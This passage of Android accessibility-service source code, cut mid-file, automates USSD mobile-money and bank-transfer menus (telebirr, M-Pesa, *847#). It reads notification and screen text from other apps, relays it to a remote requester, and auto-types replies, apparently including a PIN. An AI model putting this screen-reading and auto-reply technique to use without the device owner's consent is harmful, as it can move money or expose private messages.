            String ownPkg = getPackageName() != null ? getPackageName().toLowerCase(Locale.US) : "";
            if (!pkg.equals(ownPkg)) {
                String notifLine = extractNotificationOrToastText(event);
                if (!notifLine.isEmpty() && !notifLine.equals(lastAppendedNotifText)) {
                    lastAppendedNotifText = notifLine;
                    sawRemoteDialog = true;
                    if (lastRemoteScreenText.isEmpty()) {
                        lastRemoteScreenText = notifLine;
                    } else if (!lastRemoteScreenText.contains(notifLine)) {
                        String combined = lastRemoteScreenText + "\n" + notifLine;
                        if (combined.length() > 1400) {
                            combined = combined.substring(combined.length() - 1400);
                        }
                        lastRemoteScreenText = combined;
                    }
                    lastRemoteSentTime = now;
                    if (waitingPostCloseNotifications) {
                        remotePostCloseWindowUntilMs = Math.max(remotePostCloseWindowUntilMs, now + 2200L);
                        mainHandler.removeCallbacks(delayedFinishRemoteUssdRunnable);
                        mainHandler.postDelayed(delayedFinishRemoteUssdRunnable, 2200L);
                    }
                    emitRemoteUssdEvent(activeRemoteRequestId, "screen", lastRemoteScreenText, false, null);
                }
            }
            return;
        }

        if (isKeyboardPkg(pkg)) {
            return;
        }
        boolean looksLikeTelecom = isTelecomPackage(pkg);

        if (!looksLikeTelecom) {
            if (!waitingPostCloseNotifications
                && sawRemoteDialog
                && (now - remoteStartedAtMs) > 1500L
                && (now - lastTelecomEventAtMs) > 650L
                && !isCurrentRootTelecom()) {
                scheduleRemoteUssdCompletion();
            }
            return;
        }

        lastTelecomEventAtMs = now;
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) {
            root = event.getSource();
        }
        if (root == null) return;

        String rawText = getAllText(root).trim();
        if (rawText.isEmpty()) {
            StringBuilder evSb = new StringBuilder();
            List<CharSequence> evTexts = event.getText();
            if (evTexts != null) {
                for (CharSequence cs : evTexts) {
                    if (cs != null && cs.length() > 0) {
                        evSb.append(cs).append("\n");
                    }
                }
            }
            rawText = evSb.toString().trim();
        }
        if (rawText.isEmpty()) return;

        String normalized = rawText.replaceAll("\\n{2,}", "\n").trim();
        if (normalized.length() > 1400) {
            normalized = normalized.substring(0, 1400);
        }
        boolean hasInput = hasEditableNode(root);
        sawRemoteDialog = true;

        if (waitingPostCloseNotifications) {
            waitingPostCloseNotifications = false;
            mainHandler.removeCallbacks(delayedFinishRemoteUssdRunnable);
        }

        if (!normalized.equals(lastTelecomBaseText) || (now - lastRemoteSentTime) >= 1200L) {
            lastTelecomBaseText = normalized;
            if (!lastAppendedNotifText.isEmpty() && !normalized.contains(lastAppendedNotifText)) {
                lastRemoteScreenText = normalized + "\n" + lastAppendedNotifText;
            } else {
                lastRemoteScreenText = normalized;
            }
            lastRemoteSentTime = now;
            emitRemoteUssdEvent(activeRemoteRequestId, "screen", lastRemoteScreenText, hasInput, null);
        }
    }

    private boolean hasEditableNode(AccessibilityNodeInfo node) {
        if (node == null) return false;
        if (node.isEditable()) return true;
        CharSequence cls = node.getClassName();
        if (cls != null && cls.toString().toLowerCase(Locale.US).contains("edittext")) {
            return true;
        }
        int count = node.getChildCount();
        for (int i = 0; i < count; i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null && hasEditableNode(child)) {
                return true;
            }
        }
        return false;
    }

    private AccessibilityNodeInfo findFirstEditableNode(AccessibilityNodeInfo node) {
        if (node == null) return null;
        if (node.isEditable()) return node;
        CharSequence cls = node.getClassName();
        if (cls != null && cls.toString().toLowerCase(Locale.US).contains("edittext")) {
            return node;
        }
        int count = node.getChildCount();
        for (int i = 0; i < count; i++) {
            AccessibilityNodeInfo found = findFirstEditableNode(node.getChild(i));
            if (found != null) return found;
        }
        return null;
    }

    private AccessibilityNodeInfo findButtonByLabelsRecursive(AccessibilityNodeInfo node, String[] labels) {
        if (node == null || labels == null) return null;
        if (!node.isEditable()) {
            CharSequence txt = node.getText();
            CharSequence desc = node.getContentDescription();
            String t = txt != null ? txt.toString().trim() : "";
            String d = desc != null ? desc.toString().trim() : "";
            for (String label : labels) {
                if (label == null) continue;
                if ((!t.isEmpty() && t.equalsIgnoreCase(label)) || (!d.isEmpty() && d.equalsIgnoreCase(label))) {
                    if (node.isClickable() && node.isEnabled()) {
                        return node;
                    }
                    AccessibilityNodeInfo parent = node.getParent();
                    if (parent != null && parent.isClickable() && parent.isEnabled()) {
                        return parent;
                    }
                }
            }
        }
        int count = node.getChildCount();
        for (int i = 0; i < count; i++) {
            AccessibilityNodeInfo found = findButtonByLabelsRecursive(node.getChild(i), labels);
            if (found != null) return found;
        }
        return null;
    }

    private boolean clickButtonByLabels(AccessibilityNodeInfo root, String[] labels) {
        if (root == null || labels == null) return false;
        try {
            AccessibilityNodeInfo matched = findButtonByLabelsRecursive(root, labels);
            if (matched != null) {
                if (matched.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                    return true;
                }
            }
        } catch (Throwable ignored) {
        }
        for (String label : labels) {
            try {
                List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByText(label);
                if (nodes != null) {
                    for (AccessibilityNodeInfo node : nodes) {
                        if (node == null || node.isEditable()) continue;
                        CharSequence nt = node.getText();
                        String nts = nt != null ? nt.toString().trim() : "";
                        if (nts.length() > 24) continue;
                        if (node.isClickable() && node.isEnabled()) {
                            return node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        }
                        AccessibilityNodeInfo parent = node.getParent();
                        if (parent != null && parent.isClickable() && parent.isEnabled()) {
                            return parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    public boolean replyActiveUssdDialog(final String replyText) {
        if (replyText == null || replyText.trim().isEmpty()) return false;
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo input = findFirstEditableNode(root);
            if (input != null) {
                input.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
                if (input.isClickable()) {
                    input.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                }
                Bundle args = new Bundle();
                args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, replyText.trim());
                input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
            }
            return clickButtonByLabels(root, new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Submit", "Confirm", "ላክ", "እሺ"});
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static String extractMenuOptionNumber(String text, String labelPattern, String fallbackNum) {
        if (text != null && labelPattern != null) {
            try {
                Matcher m = Pattern.compile(
                    "(?i)(?:^|\\r?\\n)\\s*(\\d{1,2})\\s*[.):\\-]?\\s*" + labelPattern
                ).matcher(text);
                if (m.find() && m.group(1) != null && !m.group(1).trim().isEmpty()) {
                    return m.group(1).trim();
                }
            } catch (Throwable ignored) {
            }
        }
        return fallbackNum;
    }

    private void sendTelebirrStepReplyAsync(final int stage, final String replyText) {
        if (replyText == null || replyText.trim().isEmpty()) return;
        final long startMs = System.currentTimeMillis();
        if (telebirrReplyPending && (startMs - telebirrReplyPendingAtMs) < 1200L) {
            return;
        }
        final String cleanReply = replyText.trim();
        try {
            AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
            if (root == null) return;
            AccessibilityNodeInfo input = findFirstEditableNode(root);
            if (input == null) return;

            input.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
            if (input.isClickable()) {
                input.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
            boolean setOk = input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
            if (!setOk) {
                return;
            }

            telebirrReplyPending = true;
            telebirrReplyPendingAtMs = startMs;
            lastCapturedTime = startMs;

            mainHandler.postDelayed(new Runnable() {
                @Override
                public void run() {
                    try {
                        if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) {
                            telebirrReplyPending = false;
                            return;
                        }
                        AccessibilityNodeInfo freshRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
                        if (freshRoot == null) {
                            telebirrReplyPending = false;
                            return;
                        }
                        // Safety check: if confirmation screen with receiver name arrived already, extract & close without sending
                        String currentText = getAllText(freshRoot);
                        String maybeName = parseAccountName(currentText);
                        if (maybeName != null && !maybeName.isEmpty()) {
                            telebirrReplyPending = false;
                            resetLocalUssdPaginationState();
                            clearPendingLocalUssdMeta();
                            finishLocalReceiverExtraction(freshRoot, maybeName);
                            return;
                        }
                        AccessibilityNodeInfo freshInput = findFirstEditableNode(freshRoot);
                        if (freshInput != null) {
                            CharSequence curTxt = freshInput.getText();
                            if (curTxt == null || !cleanReply.equals(curTxt.toString().trim())) {
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
                                Bundle retryArgs = new Bundle();
                                retryArgs.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, retryArgs);
                            }
                        }
                        boolean clicked = clickButtonByLabels(
                            freshRoot,
                            new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Submit", "Confirm", "ላክ", "እሺ"}
                        );
                        long doneMs = System.currentTimeMillis();
                        telebirrReplyPending = false;
                        if (clicked) {
                            lastTelebirrAutoStage = stage;
                            lastTelebirrReplyAtMs = doneMs;
                            lastCapturedTime = doneMs;
                            mainHandler.removeCallbacks(telebirrRecheckRunnable);
                            mainHandler.postDelayed(telebirrRecheckRunnable, 1100L);
                        } else {
                            lastCapturedTime = 0L;
                            mainHandler.removeCallbacks(telebirrRecheckRunnable);
                            mainHandler.postDelayed(telebirrRecheckRunnable, 450L);
                        }
                    } catch (Throwable ignored) {
                        telebirrReplyPending = false;
                    }
                }
            }, 170L);
        } catch (Throwable ignored) {
            telebirrReplyPending = false;
        }
    }

    private static String buildBankPageSignature(String fullText) {
        if (fullText == null) return "";
        StringBuilder sb = new StringBuilder();
        String[] lines = fullText.split("\\r?\\n");
        for (String raw : lines) {
            String line = raw != null ? raw.trim() : "";
            if (line.isEmpty()) continue;
            if (line.matches("^\\d{1,2}(?:\\s*[.):\\-]\\s*|\\s+).*$")) {
                sb.append(line).append("|");
            }
        }
        String sig = sb.toString().replaceAll("\\s+", " ").trim();
        if (sig.isEmpty()) {
            sig = fullText.replaceAll("\\s+", " ").trim();
        }
        return sig.length() > 220 ? sig.substring(0, 220) : sig;
    }

    private static boolean matchesAnyHintOnLine(String fullText, String hints) {
        if (fullText == null || hints == null || hints.trim().isEmpty()) return false;
        String[] tokens = hints.split("\\|");
        String[] lines = fullText.split("\\r?\\n");
        for (String rawLine : lines) {
            String line = rawLine != null ? rawLine.trim() : "";
            if (!line.matches("^\\d{1,2}(?:\\s*[.):\\-]\\s*|\\s+).*$")) continue;
            String lowerLine = line.toLowerCase(Locale.US);
            for (String tok : tokens) {
                String cleanTok = tok != null ? tok.trim().toLowerCase(Locale.US) : "";
                if (cleanTok.length() >= 2 && (lowerLine.contains(cleanTok) || line.contains(tok.trim()))) {
                    return true;
                }
            }
        }
        return false;
    }

    private static boolean isMpesaBankListScreen(String fullText, String lowerText, String hints) {
        if (fullText == null) return false;
        if (fullText.contains("ከዝርዝሩ")
            || fullText.contains("ቢዝነስ ቁጥር")
            || fullText.contains("ገንዘብ መላክ")
            || fullText.contains("ፋይናንሺያል")
            || fullText.contains("የገንዘብ መጠን")
            || fullText.contains("ሒሳብ ቁጥር")) {
            return false;
        }
        if (fullText.contains("ንግድ ባንክ")
            || fullText.contains("አዋሽ")
            || fullText.contains("አቢሲኒያ")
            || fullText.contains("አማራ")
            || fullText.contains("ዳሽን")
            || fullText.contains("ወጋገን")
            || fullText.contains("ብርሃን")
            || fullText.contains("አንበሳ")
            || fullText.contains("ዓባይ")
            || fullText.contains("አባይ")
            || fullText.contains("ኅብረት")
            || fullText.contains("ህብረት")
            || fullText.contains("ቡና")
            || fullText.contains("ዘመን")
            || fullText.contains("እናት")
            || fullText.contains("አዲስ")
            || fullText.contains("ፀሀይ")
            || fullText.contains("ጸሀይ")
            || fullText.contains("ዘምዘም")
            || lowerText.contains("commercial bank")
            || lowerText.contains("awash")
            || lowerText.contains("abyssinia")
            || lowerText.contains("amhara bank")
            || lowerText.contains("dashen")
            || lowerText.contains("wegagen")
            || lowerText.contains("berhan")
            || lowerText.contains("anbesa")
            || lowerText.contains("lion bank")
            || lowerText.contains("abay")
            || lowerText.contains("hibret")
            || lowerText.contains("bunna")
            || lowerText.contains("zemen")
            || lowerText.contains("enat")
            || lowerText.contains("addis int")
            || lowerText.contains("tsehay")
            || lowerText.contains("zamzam")) {
            return true;
        }
        return matchesAnyHintOnLine(fullText, hints);
    }

    private static String findMpesaBankOptionOnScreen(String fullText, String hints, String expectedMenuNum) {
        if (fullText == null) return "";
        String[] lines = fullText.split("\\r?\\n");
        String[] tokens = (hints != null && !hints.trim().isEmpty()) ? hints.split("\\|") : new String[0];
        for (String rawLine : lines) {
            String line = rawLine != null ? rawLine.trim() : "";
            if (line.isEmpty()) continue;
            Matcher m = Pattern.compile("^(\\d{1,2})\\s*\\.\\s*(.+)$").matcher(line);
            if (!m.find()) continue;
            String optNum = m.group(1) != null ? m.group(1).trim() : "";
            String label = m.group(2) != null ? m.group(2).trim() : "";
            if (optNum.isEmpty() || "0".equals(optNum) || "00".equals(optNum) || "99".equals(optNum)) {
                continue;
            }
            String lowerLabel = label.toLowerCase(Locale.US);
            for (String tok : tokens) {
                String cleanTok = tok != null ? tok.trim().toLowerCase(Locale.US) : "";
                if (cleanTok.length() >= 2 && lowerLabel.contains(cleanTok)) {
                    return optNum;
                }
            }
        }
        if (expectedMenuNum != null && !expectedMenuNum.trim().isEmpty() && !"0".equals(expectedMenuNum.trim())) {
            String targetNum = expectedMenuNum.trim();
            for (String rawLine : lines) {
                String line = rawLine != null ? rawLine.trim() : "";
                Matcher m = Pattern.compile("^" + Pattern.quote(targetNum) + "\\s*\\.\\s*(.+)$").matcher(line);
                if (m.find()) {
                    String label = m.group(1) != null ? m.group(1).trim().toLowerCase(Locale.US) : "";
                    if (!label.contains("ቀጣይ") && !label.contains("ለመመለስ") && !label.contains("next") && !label.contains("back")) {
                        return targetNum;
                    }
                }
            }
        }
        return "";
    }

    private static boolean is847BankListScreen(String fullText, String lowerText, String hints) {
        if (fullText == null) return false;
        if (lowerText.contains("transfer to cbe account")
            || lowerText.contains("condominium loan")
            || lowerText.contains("transfer to other bank")
            || fullText.contains("ወደ ሌላ ባንክ")
            || fullText.contains("ወደ ሲቢኢ")
            || lowerText.contains("receiver's account")
            || lowerText.contains("receivers account")
            || lowerText.contains("account number")
            || fullText.contains("ሒሳብ ቁጥር")
            || fullText.contains("ሂሳብ ቁጥር")
            || fullText.contains("የአካውንት ቁጥር")
            || lowerText.contains("enter amount")
            || fullText.contains("የገንዘብ መጠን")
            || lowerText.contains("transfering to")
            || lowerText.contains("transferring to")
            || fullText.contains("የሂሳብ ባለቤት")
            || fullText.contains("የሒሳብ ባለቤት")
            || fullText.contains("ብር ለማውጣት")
            || fullText.contains("የአየር ሰዓት")) {
            return false;
        }
        if (lowerText.contains("select bank")
            || lowerText.contains("choose bank")
            || fullText.contains("ባንክ ይምረጡ")
            || fullText.contains("የባንክ ስም")
            || lowerText.contains("abay bank")
            || lowerText.contains("addis bank")
            || lowerText.contains("addis int")
            || lowerText.contains("ahadu bank")
            || lowerText.contains("amhara bank")
            || lowerText.contains("awash bank")
            || lowerText.contains("abyssinia bank")
            || lowerText.contains("berhan bank")
            || lowerText.contains("bunna bank")
            || lowerText.contains("cooperative bank")
            || lowerText.contains("coop bank")
            || lowerText.contains("dashen bank")
            || lowerText.contains("debub global")
            || lowerText.contains("enat bank")
            || lowerText.contains("geda bank")
            || lowerText.contains("goh betoch")
            || lowerText.contains("hibret bank")
            || lowerText.contains("hijira bank")
            || lowerText.contains("hijra bank")
            || lowerText.contains("nib bank")
            || lowerText.contains("oromia bank")
            || lowerText.contains("lion bank")
            || lowerText.contains("tsedey bank")
            || lowerText.contains("tseday bank")
            || lowerText.contains("tsehay bank")
            || lowerText.contains("rammis bank")
            || lowerText.contains("wegagen bank")
            || lowerText.contains("zamzam bank")
            || lowerText.contains("zemen bank")
            || lowerText.contains("sahal bank")
            || lowerText.contains("sidama bank")
            || lowerText.contains("siket bank")
            || lowerText.contains("shabelle bank")
            || lowerText.contains("omo bank")
            || lowerText.contains("sinqee")
            || lowerText.contains("siinqee")
            || fullText.contains("ዓባይ")
            || fullText.contains("አባይ")
            || fullText.contains("አሐዱ")
            || fullText.contains("አሀዱ")
            || fullText.contains("አማራ")
            || fullText.contains("አዋሽ")
            || fullText.contains("አቢሲኒያ")
            || fullText.contains("ብርሃን")
            || fullText.contains("ብርሀን")
            || fullText.contains("ቡና")
            || fullText.contains("ዳሽን")
            || fullText.contains("ደቡብ")
            || fullText.contains("እናት")
            || fullText.contains("ገዳ")
            || fullText.contains("ጎህ")
            || fullText.contains("ህብረት")
            || fullText.contains("ኅብረት")
            || fullText.contains("ሂጅራ")
            || fullText.contains("ንብ")
            || fullText.contains("ኦሮሚያ")
            || fullText.contains("አንበሳ")
            || fullText.contains("ፀደይ")
            || fullText.contains("ጸደይ")
            || fullText.contains("ፀሐይ")
            || fullText.contains("ጸሀይ")
            || fullText.contains("ራሚስ")
            || fullText.contains("ወጋገን")
            || fullText.contains("ዘምዘም")
            || fullText.contains("ዘመን")
            || fullText.contains("ሳሀል")
            || fullText.contains("ሳሃል")
            || fullText.contains("ሲዳማ")
            || fullText.contains("ስኬት")
            || fullText.contains("ሸበሌ")
            || fullText.contains("ኦሞ")
            || fullText.contains("ስንቄ")) {
            return true;
        }
        boolean hasNumberedMenu = Pattern.compile("(?m)^\\s*1(?:\\s*[.):\\-]\\s*|\\s+)[A-Za-z\\u1200-\\u137F]").matcher(fullText).find()
            && Pattern.compile("(?m)^\\s*2(?:\\s*[.):\\-]\\s*|\\s+)(?!cancel\\b|no\\b|ሰርዝ|አይ)[A-Za-z\\u1200-\\u137F]", Pattern.CASE_INSENSITIVE).matcher(fullText).find();
        if (hasNumberedMenu && !fullText.contains("ብር ለመላክ") && !lowerText.contains("send money")
            && (lowerText.contains("bank") || fullText.contains("ባንክ"))) {
            return true;
        }
        return matchesAnyHintOnLine(fullText, hints);
    }

    private static String find847BankOptionOnScreen(String fullText, String hints, String expectedMenuNum) {
        if (fullText == null) return "";
        String[] lines = fullText.split("\\r?\\n");
        String[] tokens = (hints != null && !hints.trim().isEmpty()) ? hints.split("\\|") : new String[0];
        for (String rawLine : lines) {
            String line = rawLine != null ? rawLine.trim() : "";
            if (line.isEmpty()) continue;
            Matcher m = Pattern.compile("^(\\d{1,2})(?:\\s*[.):\\-]\\s*|\\s+)(.+)$").matcher(line);
            if (!m.find()) continue;
            String optNum = m.group(1) != null ? m.group(1).trim() : "";
            String label = m.group(2) != null ? m.group(2).trim() : "";
            if (optNum.isEmpty() || "0".equals(optNum) || "00".equals(optNum) || "99".equals(optNum)) {
                continue;
            }
            String lowerLabel = label.toLowerCase(Locale.US);
            if (lowerLabel.equals("next")
                || lowerLabel.equals("next page")
                || lowerLabel.equals("more")
                || lowerLabel.equals("back")
                || lowerLabel.equals("cancel")
                || lowerLabel.contains("ቀጣይ")
                || lowerLabel.contains("ተጨማሪ")
                || lowerLabel.contains("ለመመለስ")
                || lowerLabel.contains("ዋና ማውጫ")
                || lowerLabel.contains("ሰርዝ")) {
                continue;
            }
            for (String tok : tokens) {
                String cleanTok = tok != null ? tok.trim().toLowerCase(Locale.US) : "";
                if (cleanTok.length() >= 2 && (lowerLabel.contains(cleanTok) || label.contains(tok.trim()))) {
                    return optNum;
                }
            }
        }
        if (tokens.length == 0 && expectedMenuNum != null && !expectedMenuNum.trim().isEmpty() && !"0".equals(expectedMenuNum.trim())) {
            String targetNum = expectedMenuNum.trim();
            for (String rawLine : lines) {
                String line = rawLine != null ? rawLine.trim() : "";
                Matcher m = Pattern.compile("^" + Pattern.quote(targetNum) + "(?:\\s*[.):\\-]\\s*|\\s+)(.+)$").matcher(line);
                if (m.find()) {
                    String label = m.group(1) != null ? m.group(1).trim().toLowerCase(Locale.US) : "";
                    if (!label.contains("ቀጣይ")
                        && !label.contains("ተጨማሪ")
                        && !label.contains("ለመመለስ")
                        && !label.equals("next")
                        && !label.equals("more")
                        && !label.equals("back")) {
                        return targetNum;
                    }
                }
            }
        }
        return "";
    }

    private static String find847NextOptionNumber(String fullText) {
        if (fullText == null) return "";
        // Note: Java regex \b is ASCII-only and never matches after Ethiopic letters like ቀጣይ
        Matcher nextM = Pattern.compile(
            "(?im)^\\s*(\\d{1,2})\\s*[.):\\-]?\\s*(?:Next(?:\\s*Page)?|More(?:\\s*Banks)?|ቀጣይ(?:\\s*ገጽ)?|ተጨማሪ|ሌሎች(?:\\s*ባንኮች)?)(?:\\s|$|[.):\\-])"
        ).matcher(fullText);
        if (nextM.find() && nextM.group(1) != null) {
            return nextM.group(1).trim();
        }
        return "";
    }

    private void sendBankStepReplyAsync(
        final int stage,
        final String replyText,
        final String pageSig,
        final boolean isNextPage99
    ) {
        if (replyText == null || replyText.trim().isEmpty()) return;
        final long startMs = System.currentTimeMillis();
        if (bankReplyPending && (startMs - bankReplyPendingAtMs) < 1200L) {
            return;
        }
        final String cleanReply = replyText.trim();
        try {
            AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
            if (root == null) return;
            AccessibilityNodeInfo input = findFirstEditableNode(root);
            if (input == null) return;

            input.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
            if (input.isClickable()) {
                input.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
            boolean setOk = input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
            if (!setOk) {
                mainHandler.removeCallbacks(bankRecheckRunnable);
                mainHandler.postDelayed(bankRecheckRunnable, 350L);
                return;
            }

            bankReplyPending = true;
            bankReplyPendingAtMs = startMs;
            lastCapturedTime = startMs;

            mainHandler.postDelayed(new Runnable() {
                @Override
                public void run() {
                    try {
                        if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) {
                            bankReplyPending = false;
                            return;
                        }
                        AccessibilityNodeInfo freshRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
                        if (freshRoot == null) {
                            bankReplyPending = false;
                            mainHandler.removeCallbacks(bankRecheckRunnable);
                            mainHandler.postDelayed(bankRecheckRunnable, 450L);
                            return;
                        }
                        String currentText = getAllText(freshRoot);
                        String maybeName = parseAccountName(currentText);
                        if (maybeName != null && !maybeName.isEmpty()) {
                            bankReplyPending = false;
                            if (hasMpesaNextPage(currentText) && !hasSentMpesaNextPage && findFirstEditableNode(freshRoot) != null) {
                                sendMpesaConfirmNextPageAsync(maybeName);
                                return;
                            }
                            resetLocalUssdPaginationState();
                            clearPendingLocalUssdMeta();
                            finishLocalReceiverExtraction(freshRoot, maybeName);
                            return;
                        }
                        AccessibilityNodeInfo freshInput = findFirstEditableNode(freshRoot);
                        if (freshInput != null) {
                            CharSequence curTxt = freshInput.getText();
                            if (curTxt == null || !cleanReply.equals(curTxt.toString().trim())) {
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
                                Bundle retryArgs = new Bundle();
                                retryArgs.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, retryArgs);
                            }
                        }
                        boolean clicked = clickButtonByLabels(
                            freshRoot,
                            new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Ok", "Submit", "Confirm", "Next", "NEXT", "ላክ", "እሺ"}
                        );
                        long doneMs = System.currentTimeMillis();
                        bankReplyPending = false;
                        if (clicked) {
                            if ("*847#phone".equals(pendingLocalDialCode) && stage == 5) {
                                localPhoneLookupPinSent = true;
                            }
                            lastBankAutoStage = stage;
                            lastBankReplyAtMs = doneMs;
                            lastBankPageSig = pageSig != null ? pageSig : "";
                            if (isNextPage99) {
                                lastBankPageSent99Count++;
                            }
                            lastCapturedTime = doneMs;
                            mainHandler.removeCallbacks(bankRecheckRunnable);
                            mainHandler.postDelayed(bankRecheckRunnable, 1000L);
                        } else {
                            lastCapturedTime = 0L;
                            mainHandler.removeCallbacks(bankRecheckRunnable);
                            mainHandler.postDelayed(bankRecheckRunnable, 450L);
                        }
                    } catch (Throwable ignored) {
                        bankReplyPending = false;
                    }
                }
            }, 170L);
        } catch (Throwable ignored) {
            bankReplyPending = false;
        }
    }

    private void sendMpesaConfirmNextPageAsync(final String partialName) {
        if (partialName == null || partialName.trim().isEmpty()) return;
        final long startMs = System.currentTimeMillis();
        pendingMpesaPartialName = partialName.trim();
        hasSentMpesaNextPage = true;
        mpesaNextSentAtMs = startMs;
        mainHandler.removeCallbacks(mpesaPage2FallbackRunnable);
        mainHandler.postDelayed(mpesaPage2FallbackRunnable, 2800L);

        try {
            AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
            if (root == null) return;
            AccessibilityNodeInfo input = findFirstEditableNode(root);
            if (input == null) return;
            input.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
            if (input.isClickable()) {
                input.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, "99");
            boolean setOk = input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
            if (!setOk) return;
            lastCapturedTime = startMs;

            mainHandler.postDelayed(new Runnable() {
                @Override
                public void run() {
                    try {
                        if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) return;
                        AccessibilityNodeInfo freshRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
                        if (freshRoot == null) return;
                        String freshText = getAllText(freshRoot);
                        if (!hasMpesaNextPage(freshText) && isMpesaFinalConfirmScreen(freshText)) {
                            String cont = parseMpesaPage2Continuation(freshText);
                            String combined = pendingMpesaPartialName;
                            if (!cont.isEmpty()) {
                                String upperBase = combined.toUpperCase(Locale.US);
                                String upperCont = cont.toUpperCase(Locale.US);
                                if (!upperBase.endsWith(upperCont) && !upperBase.contains(upperCont)) {
                                    combined = (combined + " " + cont).replaceAll("\\s+", " ").trim();
                                }
                            }
                            resetLocalUssdPaginationState();
                            finishLocalReceiverExtraction(freshRoot, combined);
                            return;
                        }
                        AccessibilityNodeInfo freshInput = findFirstEditableNode(freshRoot);
                        if (freshInput != null) {
                            CharSequence curTxt = freshInput.getText();
                            if (curTxt == null || !"99".equals(curTxt.toString().trim())) {
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
                                Bundle retryArgs = new Bundle();
                                retryArgs.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, "99");
                                freshInput.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, retryArgs);
                            }
                        }
                        clickButtonByLabels(
                            freshRoot,
                            new String[]{"Send", "SEND", "Reply", "REPLY", "OK", "Submit", "Confirm", "ላክ", "እሺ"}
                        );
                        lastCapturedTime = System.currentTimeMillis();
                    } catch (Throwable ignored) {
                    }
                }
            }, 170L);
        } catch (Throwable ignored) {
        }
    }

    private void sendWalletMpesaStepReplyAsync(
        final int stage,
        final String replyText,
        final String pageSig,
        final boolean isNextPage99
    ) {
        if (replyText == null || replyText.trim().isEmpty()) return;
        final long startMs = System.currentTimeMillis();
        if (walletMpesaReplyPending && (startMs - walletMpesaReplyPendingAtMs) < 1200L) {
            return;
        }
        final String cleanReply = replyText.trim();
        try {
            AccessibilityNodeInfo root = resolveTelecomRoot(getRootInActiveWindow(), null);
            if (root == null) return;
            AccessibilityNodeInfo input = findFirstEditableNode(root);
            if (input == null) return;

            input.performAction(AccessibilityNodeInfo.ACTION_FOCUS);
            if (input.isClickable()) {
                input.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            }
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, cleanReply);
            boolean setOk = input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
            if (!setOk) {
                return;
            }

            walletMpesaReplyPending = true;
            walletMpesaReplyPendingAtMs = startMs;
            lastCapturedTime = startMs;

            mainHandler.postDelayed(new Runnable() {
                @Override
                public void run() {
                    try {
                        if (!MainActivity.isExpectingUssdResponse || isRemoteOwnerUssdActive) {
                            walletMpesaReplyPending = false;
                            return;
                        }
                        AccessibilityNodeInfo freshRoot = resolveTelecomRoot(getRootInActiveWindow(), null);
                        if (freshRoot == null) {
                            walletMpesaReplyPending = false;
                            return;
                        }
                        String currentText = getAllText(freshRoot);
                        String maybeName = parseAccountName(currentText);
                        if (maybeName != null && !maybeName.isEmpty()) {
                            walletMpesaReplyPending = false;
                            if (hasMpesaNextPage(currentText) && !hasSentMpesaNextPage && findFirstEditableNode(freshRoot) != null) {
                                sendMpesaConfirmNextPageAsync(maybeName);
                                return;
                            }
                            resetLocalUssdPaginationState();
                            clearPendingLocalUssdMeta();
                            finishLocalReceiverExtraction(freshRoot, maybeName);
                            return;
                        }
                        AccessibilityNodeInfo freshInput = findFirstEditableNode(freshRoot);
                        if (freshInput != null) {
                            CharSequence curTxt = freshInput.getText();
                            if (curTxt == null || !cleanReply.equals(curTxt.toString().trim())) {
